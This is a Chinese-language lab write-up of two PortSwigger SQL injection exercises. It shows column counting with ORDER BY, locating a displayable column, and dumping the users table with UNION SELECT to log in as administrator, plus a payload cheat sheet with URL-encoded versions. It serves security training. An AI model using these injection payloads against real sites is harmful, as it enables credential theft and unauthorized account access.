# 2026-12-09 PortSwigger Lab 3 + Lab 4：UNION 注入完整链路

## 一、Lab 3：找到能回显字符串的列

### 实验信息

- **实验名**：SQL injection UNION attack, finding a column containing text
- **链接**：`https://portswigger.net/web-security/sql-injection/union-attacks/lab-find-column-containing-text`
- **目标**：让数据库返回随机字符串（如 `K4KbBi`）并显示在页面上

### 第 1 步：数列数

```
?category=Gifts' ORDER BY 1--    ← 正常
?category=Gifts' ORDER BY 2--    ← 正常
?category=Gifts' ORDER BY 3--    ← 正常
?category=Gifts' ORDER BY 4--    ← Internal Server Error
```

**结论：3 列。**

### 第 2 步：找哪列能显示字符串

依次把固定字符串放到三个位置：

```
?category=Gifts' UNION SELECT 'K4KbBi',NULL,NULL--    ← 第 1 列
?category=Gifts' UNION SELECT NULL,'K4KbBi',NULL--    ← 第 2 列 ✅
?category=Gifts' UNION SELECT NULL,NULL,'K4KbBi'--    ← 第 3 列
```

**第 2 列显示了 `K4KbBi`，说明第 2 列是回显位。**

### 判定结果

`LAB` 变成 `Solved`。

### 原理

- `UNION SELECT` 的行会追加到原查询结果后面
- 哪一列能在页面上显示出来，哪一列就是「数据出口」
- 找到出口后，就能用 `username,password` 替换固定字符串，读取真实数据

---

## 二、Lab 4：从其他表读取数据并登录

### 实验信息

- **实验名**：SQL injection UNION attack, retrieving data from other tables
- **链接**：`https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-data-from-other-tables`
- **目标**：用 `administrator` 账号登录

### 第 1 步：数列数

```
?category=Gifts' ORDER BY 2--    ← 正常
?category=Gifts' ORDER BY 3--    ← 报错
```

**结论：2 列。**

### 第 2 步：验证两列都能放字符串

```
?category=Gifts' UNION SELECT 'a','b'--
```

页面正常 → 两列都能回显字符串。

### 第 3 步：读 users 表

```
?category=Gifts' UNION SELECT username,password FROM users--
```

**页面底部显示了所有账号密码：**

```
administrator - [密码]
wiener - [密码]
```

### 第 4 步：登录

用 `administrator` + 读到的密码点 **My account** 登录。

### 判定结果

`LAB` 变成 `Solved`，页面显示 `Your username is: administrator`。

---

## 三、完整攻击链

```
┌─────────────────────────────────────────────┐
│ 1. 找注入点                                  │
│    ?category=Gifts                           │
├─────────────────────────────────────────────┤
│ 2. 数列数                                    │
│    ORDER BY 1/2/3... 直到报错                │
├─────────────────────────────────────────────┤
│ 3. 找能回显的列                              │
│    把 'abc' 依次放到每个位置                 │
├─────────────────────────────────────────────┤
│ 4. 读数据                                    │
│    UNION SELECT username,password FROM users │
├─────────────────────────────────────────────┤
│ 5. 利用数据                                  │
│    用 administrator 密码登录                 │
└─────────────────────────────────────────────┘
```

## 四、关键 Payload 速查

```sql
-- 数列（Lab 3：3 列；Lab 4：2 列）
?category=Gifts' ORDER BY 1--
?category=Gifts' ORDER BY 2--
?category=Gifts' ORDER BY 3--
?category=Gifts' ORDER BY 4--

-- 找回显位
?category=Gifts' UNION SELECT 'K4KbBi',NULL,NULL--
?category=Gifts' UNION SELECT NULL,'K4KbBi',NULL--
?category=Gifts' UNION SELECT NULL,NULL,'K4KbBi'--

-- 读 users 表
?category=Gifts' UNION SELECT username,password FROM users--
```

URL 编码版本：

```
%27%20ORDER%20BY%203--
%27%20UNION%20SELECT%20%27K4KbBi%27%2CNULL%2CNULL--
%27%20UNION%20SELECT%20username%2Cpassword%20FROM%20users--
```

## 五、两个实验的对比

| | Lab 3 | Lab 4 |
|---|---|---|
| 列数 | 3 | 2 |
| 目标 | 显示指定字符串 | 登录 administrator |
| 关键动作 | 找哪列能回显 | 读 users 表 |
| 判定 | 字符串出现 | 登录成功 |

**Lab 3 是「找出口」，Lab 4 是「用出口」。**

## 六、教训

1. **先数列，再找位置，最后读数据**——顺序不能乱
2. `NULL` 适合数列（任何类型都能接受）
3. 固定字符串适合找位置（能直接看到是否显示）
4. 注入行追加在页面**底部**，要往下滚
5. 两列都能回显时，`username,password` 都能读出来
6. URL 里 `category=` 不要重复，改参数时先清空 `?` 后面的内容
7. `ORDER BY` 报错是列数的「边界信号」

## 七、下一步

- 继续 PortSwigger：查数据库版本、查表结构、盲注
- 用 Burp Repeater 反复调 payload，效率比地址栏高
- 把这三个实验的 payload 记进速查手册
